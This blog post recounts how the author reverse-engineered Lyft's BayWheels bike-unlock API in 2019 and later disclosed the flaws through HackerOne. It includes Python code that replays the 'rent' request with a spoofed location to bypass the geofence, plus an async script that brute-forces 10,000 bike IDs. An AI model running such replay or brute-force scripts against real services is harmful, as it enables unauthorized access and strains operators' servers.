---
title: Reverse engineering Lyft bikes for fun (and profit?)
slug: lyft-bikes
date: January 2026
reading_time: 12 min read
hn: 46721703
published: 2026-01-22
description: How I spent a month reverse engineering Lyft's private API, bypassing SSL encryption, chasing loose bikes across the city, and somehow making a profit.
image: /images/blog/lyft-bikes/og.png
---

One cold San Francisco summer morning in Haight-Ashbury, my commute down to Market was interrupted by the sight of a lucky duck taking the last Lyft bike – again.

"I should really just wake up 15 minutes earlier", I thought, fleetingly. Then instead proceeded to spend the next month reverse engineering Lyft's private API, bypassing SSL encryption, chasing loose bikes across the city, triggering an internal incident, and somehow making a profit.

I learned a lot doing this, so I'm writing it up in case you might too.

<details id="technical-summary" class="details-block">
<summary>&nbsp;Technical summary, for the impatient (spoilers!)</summary>

Goal: Remotely unlock a Lyft bike.

Steps:
1. [Capturing iOS App Encrypted Traffic](#capturing-ios-app-encrypted-traffic) – to re-construct request
1. [Replaying Modified Unlock Request](#replaying-modified-unlock-request) – to bypass geofence
1. [Brute-forcing Bike ID](#brute-forcing-bike-id) – since not available remotely

## Capturing iOS App Encrypted Traffic

I used Charles Proxy to capture outgoing requests from the Lyft app on my iPhone.

<picture>
  <source srcset="/images/blog/lyft-bikes/charles-proxy-routing-white.webp" media="(prefers-color-scheme: dark)">
  <img src="/images/blog/lyft-bikes/charles-proxy-routing-black.webp" alt="Diagram: the Lyft app on my phone talks to Charles Proxy on my laptop, which talks to the Lyft API at lyft.com." width="1440" height="439" loading="lazy" class="img-inset">
</picture>

Charles supports `SSL Proxying`, which injects its own ephemeral certificates during SSL handshake, making sure requests from both sides are being signed with keys it controls.
<picture>
  <source srcset="/images/blog/lyft-bikes/normal-handshake-white.webp" media="(prefers-color-scheme: dark)">
  <img src="/images/blog/lyft-bikes/normal-handshake-black.webp" alt="Diagram of a normal SSL handshake: the phone says hello, and the Lyft API sends back its public key while keeping its private key." width="1440" height="644" loading="lazy" class="img-inset">
</picture>

<picture>
  <source srcset="/images/blog/lyft-bikes/intercepted-handshake-white.webp" media="(prefers-color-scheme: dark)">
  <img src="/images/blog/lyft-bikes/intercepted-handshake-black.webp" alt="Diagram of an intercepted SSL handshake: Charles Proxy sits in the middle, keeps Lyft's public key, and sends the phone its own public key instead. The phone thinks it is Lyft's." width="1440" height="797" loading="lazy" class="img-inset">
</picture>

This allows us to decrypt, read, and re-encrypt traffic in transit.

<picture>
  <source srcset="/images/blog/lyft-bikes/reading-encrypted-traffic-white.webp" media="(prefers-color-scheme: dark)">
  <img src="/images/blog/lyft-bikes/reading-encrypted-traffic-black.webp" alt="Diagram of reading encrypted traffic: the phone encrypts a message with Charles's key, and Charles Proxy decrypts it, reads it, then re-encrypts it with Lyft's key for the Lyft API." width="1440" height="770" loading="lazy" class="img-inset">
</picture>

The ephemeral certificates are signed by a Charles Certificate Authority, which needs to be installed on your phone so Charles's certificates are not rejected. SSL traffic content is then viewable.


<img src="/images/blog/lyft-bikes/api-routes.webp" alt="Charles Proxy window with sensitive details blurred: a list of captured API routes on the left, and the contents of the selected POST request on the right." width="1440" height="999" loading="lazy">

## Replaying Modified Unlock Request

From the Charles captures, we see the unlock request uses a `rent` endpoint with the following structure:

```json
POST "https://layer.bicyclesharing.net/mobile/v2/fgb/rent"

HEADERS
{
  "api-key": "sk-XXXXX",
  "authorization": "bearer-XXXXX",
  ...
}

DATA
{
  "userLocation": { "lat": 37.7714859, "lon": -122.4449036 },
  "qrCode": { "memberId": "user-XXXXX", "qrCode": "12345" },
  ...
}
```

A simple python replay script:

```python
import requests

url="https://layer.bicyclesharing.net/mobile/v2/fgb/rent"

headers={
  "api-key": "sk-XXXXX",
  "authorization": "bearer-XXXXX",
}

station_coords = { "lat": 37.7730627, "lon": -122.4390777 }    # from maps
bike_id = "12345"                                              # dummy id

data={
  "userLocation": station_coords,
  "qrCode": { "memberId": "user-XXXXX", "qrCode":  bike_id},
}

requests.post(url, headers=headers, json=data)
```

## Brute-forcing Bike ID

Bike IDs are only accessible through the physical bikes (not counting eBikes, which were out of scope), to unlock one remotely, we need to brute force it. Five-digit IDs, but in practice only the `10000` to `20000` range is used, so 10,000 IDs to try.

A naive implementation takes ~3 hours:
```python
def payload(i):
    return {
        "userLocation": station_coords,
        "qrCode": { "memberId": "mem123", "qrCode":  i},
    }

def send_one(i):
    requests.post(url, headers=headers, json=payload(i))

for i in range(10_000, 20_000):
    send_one(i)
```
But we can use `asyncio` and `aiohttp` to reduce that to ~15 seconds:

```python
import asyncio, aiohttp

async def send_one(session, i):                              # non-blocking
  async with session.post(url, headers=headers, json=payload(i)): pass

async def main():
  async with aiohttp.ClientSession() as s:
    tasks = [send_one(s, i) for i in range(10_000, 20_000)]  # start all
    await asyncio.gather(*tasks)                             # wait for all

asyncio.run(main())
```

Et voilà.

</details>

> **Disclaimer:** This writeup is meant for educational purposes only. Vulnerabilities discussed here were disclosed to Lyft in 2019, who promptly responded and patched them. Not long after, they also introduced bike reservations as an official feature, solving my original problem and rendering the below techniques obsolete.
> 

## Table Of Contents

- [The Acquisition](#the-acquisition)
- [Intercepting iOS App Requests](#intercepting-ios-app-requests)
- [Spoofing SSL Root Certificate Authorities](#spoofing-ssl-root-certificate-authorities)
- [Anatomy of a Lyft Request](#anatomy-of-a-lyft-request)
- [I Promise it's not a Denial of Service Attack](#i-promise-its-not-a-denial-of-service-attack)
- [The Test](#the-test)
- [The Good Days](#the-good-days)
- [Hacker One](#hacker-one)
- [Closing Thoughts](#closing-thoughts)

## The Acquisition

Back in 2019 Lyft Bikes (BayWheels) used to be called [Ford GoBikes](https://automotive.lulop.com/en_EN/post/show/131501/ford-gobike-launching-in-bay-a.html), and used to be unlocked on a per-station basis. You'd generate a temporary code for a specific station on your app, then punch it into that station which would release a random bike.

<img src="/images/blog/lyft-bikes/ford-gobikes.webp" alt="Two screenshots of the Ford GoBike app, showing maps of San Francisco dotted with bike stations." width="1024" height="910" loading="lazy" style="border-radius: 8px">

My goal was to make sure nobody would take a bike while I was en route to the station, so what if I just kept manually generating codes until I arrived? Maybe that might block others from doing so. So I tried it. No luck. Generating a code didn't block others, and that was the only way to unlock bikes. Welp, nothing left to try...

...until the next day when Lyft, who had apparently just [acquired](https://www.lyft.com/blog/posts/lyft-to-acquire-us-bikeshare-leader) Ford GoBikes, [rebranded](https://www.lyft.com/blog/posts/introducing-bay-wheels-new-bikes-and-a-new-name) it to BayWheels, and changed the whole unlock mechanism. All hail Lyft.


The new BayWheels map also showed bikes at stations, but now you'd unlock a bike directly by scanning a QR code on it. Each bike also had a 5-digit number you could use in case scanning didn't work. Cool! This means maybe if I typed a bike's code into my app when I left my house, it would be unlocked (and hopefully still there) by the time I arrived? So I tried it.

`You are too far from this station.`

They had geofenced it. I spent a solid day Googling how to spoof GPS on iPhone but no luck. I then wondered, fatefully, "what does the app actually send to Lyft during an unlock?", and my journey of capturing encrypted iOS traffic began.

## Intercepting iOS App Requests

If you've used [Chrome DevTools](https://developer.chrome.com/docs/devtools) (aka `Inspect Element`) you may have noticed a `Network` tab that lets you see the traffic between a website and its backend. Unfortunately it's not so simple for iOS. Some helpful Reddit posts led me to [Charles Proxy](https://www.charlesproxy.com/) which lets you see *all* traffic from your computer, and a friendly [eight sentences](https://www.charlesproxy.com/documentation/faqs/using-charles-from-an-iphone/) explained how to wire it up to my phone's traffic. It's basically a consensual [man-in-the-middle attack](https://en.wikipedia.org/wiki/Man-in-the-middle_attack).

First I had to forward my phone's traffic to Charles on my laptop. To do this I enabled "HTTP Proxy" on my phone's wifi settings, and set the `[ip]:[port]` to `192.168.0.7:8888`:

- `192.168.0.7` is my laptop's local IP which I got by running `ipconfig getifaddr en0`
- `8888` is the port Charles Proxy is running on


<picture>
  <source srcset="/images/blog/lyft-bikes/charles-proxy-routing-white.webp" media="(prefers-color-scheme: dark)">
  <img src="/images/blog/lyft-bikes/charles-proxy-routing-black.webp" alt="Diagram: the Lyft app on my phone talks to Charles Proxy on my laptop, which talks to the Lyft API at lyft.com." width="1440" height="439" loading="lazy" class="img-inset">
</picture>

Now my traffic was being forwarded to Charles Proxy and huzzah! I could see all requests coming out of my phone. But... I can't see the content? Oh, right. SSL[^8] encryption. The thing making sure we can trust the internet was getting in my way.

## Spoofing SSL Root Certificate Authorities

SSL ensures traffic from the Lyft app is encrypted using the `lyft.com` public key, so only `lyft.com` can decrypt it[^1]. All modern applications & websites do this, and you can find the public key on a website's [SSL certificate](https://www.cloudflare.com/learning/ssl/what-is-an-ssl-certificate/).


<picture>
  <source srcset="/images/blog/lyft-bikes/ssl-cert-dark.webp" media="(prefers-color-scheme: dark)">
  <img src="/images/blog/lyft-bikes/ssl-cert-light.webp" alt="Browser site-info popup for google.com, with a padlock and the words &quot;Connection is secure&quot;." width="666" height="304" loading="lazy" class="ssl-cert">
</picture>

In theory, this means my traffic can't be decrypted once it leaves my phone, even by me. However, Charles has a workaround: by enabling `SSL Proxying`, Charles will prevent the real `lyft.com` SSL certificate from making it back to your phone, and instead sends a new one it generates on the fly.

<picture>
  <source srcset="/images/blog/lyft-bikes/normal-handshake-white.webp" media="(prefers-color-scheme: dark)">
  <img src="/images/blog/lyft-bikes/normal-handshake-black.webp" alt="Diagram of a normal SSL handshake: the phone says hello, and the Lyft API sends back its public key while keeping its private key." width="1440" height="644" loading="lazy" class="img-inset">
</picture>

<picture>
  <source srcset="/images/blog/lyft-bikes/intercepted-handshake-white.webp" media="(prefers-color-scheme: dark)">
  <img src="/images/blog/lyft-bikes/intercepted-handshake-black.webp" alt="Diagram of an intercepted SSL handshake: Charles Proxy sits in the middle, keeps Lyft's public key, and sends the phone its own public key instead. The phone thinks it is Lyft's." width="1440" height="797" loading="lazy" class="img-inset">
</picture>

This means your phone is now encrypting `lyft.com` traffic with Charles's public key, so Charles can decrypt it, save it, then re-encrypt it with the *real* `lyft.com` cert and forward it along.

<picture>
  <source srcset="/images/blog/lyft-bikes/reading-encrypted-traffic-white.webp" media="(prefers-color-scheme: dark)">
  <img src="/images/blog/lyft-bikes/reading-encrypted-traffic-black.webp" alt="Diagram of reading encrypted traffic: the phone encrypts a message with Charles's key, and Charles Proxy decrypts it, reads it, then re-encrypts it with Lyft's key for the Lyft API." width="1440" height="770" loading="lazy" class="img-inset">
</picture>

But there's a catch – if anyone between you and Lyft can do this (coffee shop, cell provider, etc.), how can we ever know the certificate is really Lyft's? Well, your phone will reject a certificate unless it's been signed by a Certificate Authority, endorsing it actually belongs to `lyft.com`. These CAs are third-party organizations acting like notaries that issue "root certificates", and your phone comes with many trusted CA root certificates pre-installed. So Charles just asks you to install one more root certificate – the Charles Root Certificate, used to sign all the other certificates Charles creates. And just like that, my phone trusts Charles, and I can see SSL traffic. [^9]

## Anatomy of a Lyft Request

So, let's unlock a bike from my phone, shall we?

`Vehicle not found.`

Right. Well, I used `12345` as the bike ID, so that's expected. Charles managed to capture some traffic anyway. Let's see if we can find the unlock request.

<img src="/images/blog/lyft-bikes/api-routes.webp" alt="Charles Proxy window with sensitive details blurred: a list of captured API routes on the left, and the contents of the selected POST request on the right." width="1440" height="999" loading="lazy">

So many requests and API routes! I see one endpoint called `rent`, which I bet is the unlock request. Let’s look at the contents.

```json
POST "https://layer.bicyclesharing.net/mobile/v2/fgb/rent"

HEADERS
{
  "api-key": "sk-XXXXX",
  "authorization": "bearer-XXXXX",
  ...
}

DATA
{
  "userLocation": { "lat": 37.7714859, "lon": -122.4449036 },
  "qrCode": { "memberId": "user-XXXXX", "qrCode": "12345" },
  ...
}
```

Yup, looks like it is. Look at these fields (*I omitted the unrelated, redacted the sensitive.*) There's some auth in the headers (`api-key`, `authorization`), the bike `qrCode` I used (`12345`), a `memberId` which I assume identifies my account, and... `userLocation` coordinates! Bingo. Now I just need to replay that request with a python script, but set the `lat`, `lon` to be right next to the station (whose coordinates I got using google maps).

```python
import requests

url="https://layer.bicyclesharing.net/mobile/v2/fgb/rent"

headers={
  "api-key": "sk-XXXXX",
  "authorization": "bearer-XXXXX",
}

station_coords = { "lat": 37.7730627, "lon": -122.4390777 }    # from maps
bike_id = "12345"                                              # dummy id

data={
  "userLocation": station_coords,
  "qrCode": { "memberId": "user-XXXXX", "qrCode":  bike_id},
}

requests.post(url, headers=headers, json=data)
```

Sweet, now I just needed a real `bike_id` to test it on. It was very late at night[^2] but I was excited, so out I went with my PJs, flip flops, and laptop to squat by my target bike. I found its ID, entered it into my script, hit run, and holy shit it worked. The bike unlocked. I re-locked it, ran back to my apartment, hit run again, ran back, and there she was. Unlocked, and inconspicuously so. Nobody would think to take it… but me.

I was in business.

## I Promise it’s not a Denial of Service Attack

Except… the bike IDs are only printed on the bikes. How would I know what `bike_id` to use without going to the station? Maybe some other request Charles captured might have all the bike IDs at a station? Short answer – no. Two days of digging through captured traffic yielded no way to fetch bike IDs.[^3]

After considering many fruitless ideas, like hiding a little camera pointed at the bikes and using OCR, I thought… could I just try all IDs? Five digits, that’s 100,000 combinations… and thinking back, I had only seen IDs between `10000` and `20000`. 10,000 loop iterations is not *that* many for python!

This runs in less than a second:

```python
for i in range(10_000, 20_000):
    print(i)
```

This, however, takes ~a second *per request*. So… ~three hours for 10,000 requests.

```python
def payload(i):
    return {
        "userLocation": station_coords,
        "qrCode": { "memberId": "mem123", "qrCode":  i},
    }

def send_one(i):
    requests.post(url, headers=headers, json=payload(i))

for i in range(10_000, 20_000):
    send_one(i)
```

But we don’t have to wait for each request to come back – we can run them in parallel. After trying `multiprocessing` and `threading`, I massaged a stack overflow code snippet I found using `aiohttp` to start a bunch of requests without blocking on a response. Here’s a slightly[^4] simplified version.

```python
import asyncio, aiohttp

async def send_one(session, i):                              # non-blocking
  async with session.post(url, headers=headers, json=payload(i)): pass

async def main():
  async with aiohttp.ClientSession() as s:
    tasks = [send_one(s, i) for i in range(10_000, 20_000)]  # start all
    await asyncio.gather(*tasks)                             # wait for all

asyncio.run(main())
```

I benchmarked this against [Postman's API](https://www.postman.com/) (meant for testing) and it ran in 15 seconds! That's ~650 RPS. But, hm… is that too much for their servers? In April 2019 [there were about 9,000 trips per day](https://www.sfmta.com/blog/11000-bikes-bike-share-expand-citywide), so even if 80% of those all happened during rush hour (8-10am, 5-7pm) that's still a whopping 0.5 RPS at its _peak_. I'd be single-handedly 1,300x-ing their peak traffic on this endpoint. To be fair, (Google informed me,) 650 RPS is not _that_ crazy for most servers. But a sudden spike like that might still look to Lyft like a [Denial-of-Service attack](https://en.wikipedia.org/wiki/Denial-of-service_attack)...

<div class="form-field">
<div class="form-label">To: security@lyft.com</div>

...which it's not. Let me know if this is an issue and I'll stop.

I'm just a student, please don't call the cops.

Sincerely,<br>
Ilan
</div>

Aaaand sent[^10]. Ok now let's run it on all the IDs.

## The Test

I'm about to run `python unlock_script.py` when a thought occurs to me: Is there _any_ chance, however slim, that I'm about to unlock every single Lyft Bike in and around the Bay Area? The geofence should prevent that, _in theory_. Only the station at my selected coordinates should respond. But what if it fails? What if– eh screw it, let's live a little. [^5]

`Enter ⏎`

10,000 IDs fly through my screen.

1000 not-so-milli seconds tick by. Then, I get my first blessed

`You are too far from this station.`

Then another. They start to trickle in, slowly at first, then suddenly flood my terminal. Ok, that's a good sign. I'm not actively unlocking the whole city. Then, another second or so passes by, until...

```
Bike 12539 unlocked
```

<img src="/images/blog/lyft-bikes/jonah-hill-excited.webp?v=2" alt="Jonah Hill screaming in excitement" width="401" height="313" loading="lazy">

Hellllll yeah! Oh my freaking god it worked! It actually wor–

```
Bike 17322 unlocked
Done.
```

Wait, what? Um. Ok? Two bikes got unlocked? That's strange, my Lyft membership only allows me to unlock one bike at a time. But hey, a) I didn't unlock the whole city, and b) it worked, so what do I care. Let's go find my bikes.

And there they were. Resting peacefully in their docks, but secretly not actually locked. If someone tried scanning it, they'd just see an error and try a different one. I had accomplished what I had set out to do.

## The Good Days

And boy was it nice. Every morning I'd wake up, get ready for work, run my script, glance at the unlocked ID (sometimes two), leisurely stroll to the station, (re-lock the second bike if necessary), and be on my merry way.

I mostly kept this to myself, and a few trusted people including my parents, who were happy for me but nervous that I was now certainly a criminal waiting to be arrested.

But what fun, and what a pleasantly happy ending to this adventure.


<div class="chat">
<div class="chat-time">Jun 21, 2019, 12:27 PM</div>
<div class="msg them">hey ilan! super random, but are you doing anything with the lyft bikes api?</div>
</div>

What.

Oh no.

<div class="chat">
<div class="msg me">Hey! um, potentially? Why?</div>
<div class="msg them">oh lmao. i'm interning here and just saw a sev email about this and for some reason thought of you</div>
</div>

Oh no.

<div class="chat">
<div class="chat-time">12:54 PM</div>
<div class="msg me">Oh lol wait is sev "severe"?</div>
<div class="msg me">Should I stop?</div>
<div class="msg them">It just means there was an incident lol</div>
<div class="msg them">were you reverse engineering endpoints?</div>
<div class="msg me">Ok I'm I don't want to get in trouble so</div>
<div class="msg them">loll</div>
<div class="msg me">Yeah, why?</div>
<div class="msg them">ok yeah that's what the email was about</div>
<div class="chat-time">12:58 PM</div>
<div class="msg me">Hmmmmm should I be nervous?</div>
<div class="msg them">It says "potentially DoS but probably just trying to reverse engineer"</div>
<div class="msg them">lmao</div>
<div class="msg them">I think just stop doing it</div>
</div>

Panic? Panic.

## Hacker One

I think I spent ~two and a half minutes hyperventilating before I decided to start using my brain. I hadn't _intended_ for this to cause an issue for Lyft: I had done the math, sanity checked with Google, and even let them know in advance. Even still, this could be interpreted maliciously and it'd be nice not to get arrested. So... what to do?

Well, how do hackers avoid getting arrested? Responsible disclosure! Companies will give bounties to people who report vulnerabilities, so hackers can keep hacking legally, and companies get to fix issues. Win-win! And maybe, just maybe, this might keep me out of jail. Win-win-win!

So I found [HackerOne](https://www.hackerone.com/), and immediately a problem: [Lyft's vulnerability disclosure guidelines](https://www.lyft.com/security#:~:text=Denial%20of%20service-,Brute%2Dforce%20attacks,-Spamming) state brute-force approaches aren't eligible. In reality, my approach wasn't bypassing anything at all – I was still unlocking a bike and paying like normal. No bugs to be reported. Although... the second bike! Definitely not normal behavior, and I wasn't getting charged for it. Let's hope it's enough to show I come in peace.


<div class="form-field">
<div class="form-label">HackerOne Report</div>

**Summary:**
This vulnerability is specifically for the BayWheels bike sharing service. By brute-forcing the https://layer.bicyclesharing.net/mobile/v2/fgb/rent endpoint, an attacker is able to unlock more than one bicycle at a given station.

**Proof of Concept:**
Trivial.

**Steps To Reproduce:**

1. Locate relevant auth info (api-key and authorization code) from downloaded app (possibly using Charles proxy MitM).
2. Discover rent endpoint (also using Charles proxy).
3. Quickly send rent requests for all possible bike IDs.
4. Retrieve bike.

**Impact:**
An attacker could unlock more than one bike without having to go through the paywall.

</div>

(Yes I'm embarrassed to say I did actually write "trivial" because I was nervous about sharing my code.)

And now we wait. Except by sheer luck[^6], my summer roommate was _also_ working at Lyft (unrelated to the intern friend who messaged me), and found the thread discussing my vulnerability report. Even though Lyft could have labeled my submission ineligible due to my somewhat... unorthodox methods, their security team treated my newbie submission seriously, asked a couple follow-ups, and eventually decided to make an exception and award me a bounty of $250. They even threw in an extra $250 bonus for a "good report"!

My goodness $500 is better than jail.

In the end I did what any (relieved, not arrested) student would do with a surprise $500 and threw an absolutely stocked little house party...

...and, naturally, invited the Lyft interns.

## Closing Thoughts

**Two-bike unlock:** While I never got confirmation, I believe the two-bike unlock issue was ultimately a race condition in the `rent` endpoint. Given the `layer.bicyclesharing.net` URL, I'm guessing Lyft inherited some legacy code during the Ford GoBikes acquisition which did not correctly handle multiple simultaneous requests from the same user. I expect they have since migrated these endpoints to their own first-party (likely more modern) backend.

**Geofence bypass:** As far as I understand, there's no easy way to enforce a geofence server-side other than timing, consistency, etc. You sort of just have to trust whatever the phone tells you.

So what did I learn?

1. Even scary "physical" systems have digital interfaces you may recognize.
1. There's few better ways to learn about a system than reverse engineering.
1. Curiosity and determination are unreasonably effective, and seem to create luck.

If you made it to the end, you might just enjoy this stuff. So I leave you with homework: **Go reverse engineer something.** Just, be nice about it.

Happy hacking.


<!-- [Hacker News Discussion →](https://news.ycombinator.com/item?id=46721703) -->

[^1]: Slight simplification. In reality, SSL [asymmetric keys](https://en.wikipedia.org/wiki/Public-key_cryptography) are slow, so they're only used during the handshake to encrypt faster [symmetric keys](https://en.wikipedia.org/wiki/Symmetric-key_algorithm#:~:text=However%2C%20symmetric%2Dkey%20encryption%20algorithms%20are%20usually%20better%20for%20bulk%20encryption.), which then encrypt everything else.

[^2]: 10:30pm in San Francisco.

[^3]: Except for eBikes, which were very few at this point, and which flash very conspicuously when unlocked as I found out after having to trek to re-lock one I accidentally unlocked across the city during testing.

[^4]: I also used [semaphores](https://en.wikipedia.org/wiki/Semaphore_(programming)) to limit concurrency, but they make the code harder to follow.

[^5]: I did, in fact, test this out with smaller ID ranges to convince myself I wasn't unlocking bikes at other stations. But I had never run the full-range test so I was still nervous (and it sounds more exciting this way.)

[^6]: Or cosmic fate.

[^8]: TLS, SSL. Tomato, potato.

[^9]: Even after this setup, I noticed some encrypted content was still not readable. Turns out some apps use Certificate Pinning, which means they come pre-installed with the server certificate they expect. So even if Charles intercepts the handshake, they will encrypt traffic with the pinned certificate. Pinned certs are a PAIN to get around. Glad I didn't have to.

[^10]: Maybe a slightly more professional version.